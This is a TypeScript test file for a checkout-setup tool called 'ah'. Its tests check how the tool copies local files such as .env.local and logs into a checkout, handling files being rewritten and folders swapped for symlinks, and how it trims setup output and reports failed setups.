  assert.deepEqual(await setUpInto(b.setups, b.main, to), {
    copied: ['.env.local', 'b.log', 'local/x.bin'],
    left: [{ path: 'a.log', why: 'is there already' }, { path: 'mine.log', why: 'is there already' }],
  });
  for (const [path, text] of [['.env.local', '.env.local\n'], ['a.log', 'edited\n'], ['b.log', 'b.log\n'], ['mine.log', 'mine.log\n'], ['local/x.bin', 'local/x.bin\n']]) assert.equal(readFileSync(join(to, path), 'utf8'), text, path);
  assert.deepEqual([...readdirSync(to), ...readdirSync(join(to, 'local'))].filter((n) => n.startsWith('.ah-')), []);
  assert.deepEqual(await copiedInto(to), ['.env.local', 'a.log', 'b.log', 'local/x.bin'], 'one that was there by itself isn’t ah’s');

  // Taken back since: nothing more is copied, and no half of one stays.
  const other = checkout(b, 'y');
  const part = partName();
  await noteCopied(other, ['b.log', part]);
  b.put(part, 'b.l', other);
  await b.answer();
  assert.equal(await setUpInto(b.setups, b.main, other), null);
  assert.deepEqual([existsSync(join(other, part)), existsSync(join(other, 'b.log'))], [false, false]);
});

test('a file that’s being written over is copied whole, or left out and said', async () => {
  const b = await bed({ 'once.log': 'before\n', 'always.log': 'x' });
  const to = checkout(b);
  // Emptied and then written, as a program saves over it.
  writeFileSync(join(b.main, 'once.log'), '');
  setTimeout(() => writeFileSync(join(b.main, 'once.log'), 'after\n'), 150);
  let n = 0;
  const writing = setInterval(() => writeFileSync(join(b.main, 'always.log'), 'x'.repeat(++n % 7)), 5);
  try {
    assert.deepEqual(await copyIn(b.main, to, ['once.log', 'always.log'], []), { copied: ['once.log'], left: [{ path: 'always.log', why: 'was being written all the while' }] });
  } finally {
    clearInterval(writing);
  }
  assert.equal(readFileSync(join(to, 'once.log'), 'utf8'), 'after\n');
  assert.ok(!existsSync(join(to, 'always.log')));
});

test('a folder that becomes a link while its file is waited for lets nothing in from where it leads', async () => {
  const b = await bed({ 'local/x.bin': 'its own\n', '.env.local': 'KEY=1\n' });
  const outside = join(b.parent, 'outside');
  b.put('x.bin', 'somebody else’s\n', outside);
  const to = checkout(b);
  // Just written, so it's looked at again; by then it has changed, and its folder is another one's.
  b.put('local/x.bin', 'its own\n');
  setTimeout(() => {
    b.put('local/x.bin', 'its own again\n');
    renameSync(join(b.main, 'local'), join(b.main, 'moved'));
    symlinkSync(outside, join(b.main, 'local'));
  }, 20);
  assert.deepEqual(await copyIn(b.main, to, ['local/x.bin', '.env.local'], ['.env.local']), { copied: ['.env.local'], left: [{ path: 'local/x.bin', why: 'is behind a link' }] });
  assert.ok(!existsSync(join(to, 'local/x.bin')));
});

test('of a screen, all is left out down to where a setup ended, whatever it says, and nothing under that', () => {
  const kept = ['installing', 'KEY=abc', 'a long line that says KEY=abc', '1. Yes', 'done'];
  const marks = marksOf(kept);
  /** A screen that shows the last `shows` of these lines, the first of them from its `at`th letter on. */
  const under = (over: string[], shows: number, { at = 0, headless = false, its = marks } = {}) => {
    const lines = over.slice(over.length - shows);
    return underSetup({ lines: lines.map((l, i) => (i ? l : l.slice(at))), at: lines.map((_, i) => i * 2), width: 80, over: { lines: over, headless } }, its);
  };
  const asks = ['Overwrite? (y/n)', '1. Yes', 'done'];
  assert.deepEqual(under([...kept, ...asks], 8), { lines: asks, at: [10, 12, 14], width: 80 }, 'the agent may say the same');
  for (let shows = 1; shows < 8; shows++) assert.deepEqual(under([...kept, ...asks], shows).lines, asks.slice(-shows), `${shows} of them in sight`);
  assert.deepEqual(under([...kept, ...asks], 4, { at: 2 }).lines, asks, 'under the end of its last line');
  assert.deepEqual(under([...kept, ...asks], 3, { at: 4 }).lines, ['write? (y/n)', '1. Yes', 'done'], 'and the end of one of the agent’s');
  assert.deepEqual(under(['says KEY=abc', ...kept.slice(3), ...asks], 5).lines, asks, 'where more of it isn’t looked at');
  assert.deepEqual(under(['of KEY=abc', ...asks], 4, { headless: true }).lines, asks, 'a line whose beginning is gone');
  assert.deepEqual(under(['$ make', 'earlier', ...kept, ...asks], 10).lines, asks, 'a wider window has more over it');
  assert.deepEqual(under([...kept.slice(0, 2), 'a long line', ...kept.slice(3), ...asks], 8).lines, asks, 'one that reads otherwise since');
  assert.deepEqual(under([...kept, 'READY', ...kept], 11).lines, ['READY', ...kept], 'the agent prints all of it again');
  assert.deepEqual(under(kept, 5).lines, []);
  assert.deepEqual(under(['READY', 'steady', ...asks], 5).lines, ['READY', 'steady', ...asks], 'it’s far up by now');
  assert.deepEqual(under(kept, 5, { its: [] }).lines, kept, 'none ran there');
  assert.deepEqual(marksOf(['a  b ']), marksOf(['a b']), 'blanks come and go where a window breaks a line');
});

test('a session whose setup didn’t go well says so in ah’s words', () => {
  const says = (kept: object, since = 0) => setupDetail(rowSetup(kept, since));
  assert.equal(says({ command: 'make' }, 5), 'Setting up the checkout');
  assert.deepEqual([says({ command: 'make', exit: 2, ended: 9 }), says({ command: 'make', exit: 130, ended: 9 }), says({ command: 'make', exit: null, ended: 9 })], ['The setup of its checkout failed', 'The setup of its checkout was stopped', 'The setup of its checkout may be unfinished']);
  assert.deepEqual([says({ command: 'make', exit: 0, ended: 9 }), says({ without: 'ask' }), setupDetail(rowSetup(undefined, 0))], [undefined, undefined, undefined]);
});
